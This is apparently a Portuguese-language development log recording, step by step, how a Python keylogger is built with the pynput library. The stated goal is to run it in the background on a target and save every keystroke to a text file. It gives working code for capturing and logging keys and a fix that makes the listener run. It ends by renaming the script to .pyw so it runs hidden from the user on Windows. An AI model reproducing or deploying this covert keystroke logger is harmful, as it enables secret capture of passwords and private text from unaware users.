## [04/12 - 16:25] - Criando ambiente de testes e definindo obejtivo
- Foi criado em uma pasta separada `Keylogger` para garantir isolamento
- No alvo, o script vai sempre rodar em segundo plano e registrar toda tecla pressionada em um arquivo .txt

## [04/12 - 16:30] - Criando o script
- Bibliotecas usadas: pynput
* Definição das teclas ignoradas:
```python
IGNORED_KEYS = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
}
```

- Execução principal:
* Caso teclas normais (letras, números e simbolos)
```python
def on_press(key):
    try:
        #caso tecla normal(letra numeros e simbolos)
        with open("keylog.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
```
* Tratando teclas especiais
```python
    except AttributeError:
        with open("keylog.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORED_KEYS:
                pass
            else:
                f.write(f"[{key}]")
```

* Mantém o código rodando:
```python
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```


## [04/12 - 17:00] - Tentando rodar o keylogger

- Instalei a biblioteca `pynput`, já estava instalada e sem erros de importação
- Executei o script, nenhuma exceção foi lançada
- Resultado: o script parece simplesmente não rodar. Nenhum erro ou bug foi encontrado

- Correção: existia um pequeno erro de logica no código que não permitia o listener executar (estava dentro da função `on_press`). Após a correção, o teste foi um sucesso e as teclas foram registradas corretamente.

### Pontos em aberto / possiveis melhorias futuras
- [ ] Acentos são registrados como caracteres separados ao invés de compostos
- [ ] Backspace apenas insere um espaço, não remove o caractere anterior no log
- [ ] Avaliar tratamento de outras teclas especiais (F1-F12, setas, etc.)


## [04/12 - 17:10] - Tornando o keylogger invisivel para o usuário (rodar em segundo plano)

-Apenas rodei o comando `ren .\keylogger.py .\keylogger.pyw`, assim usando a funcionalidade nativa do python com windows para fazer scripts rodarem em segundo plano
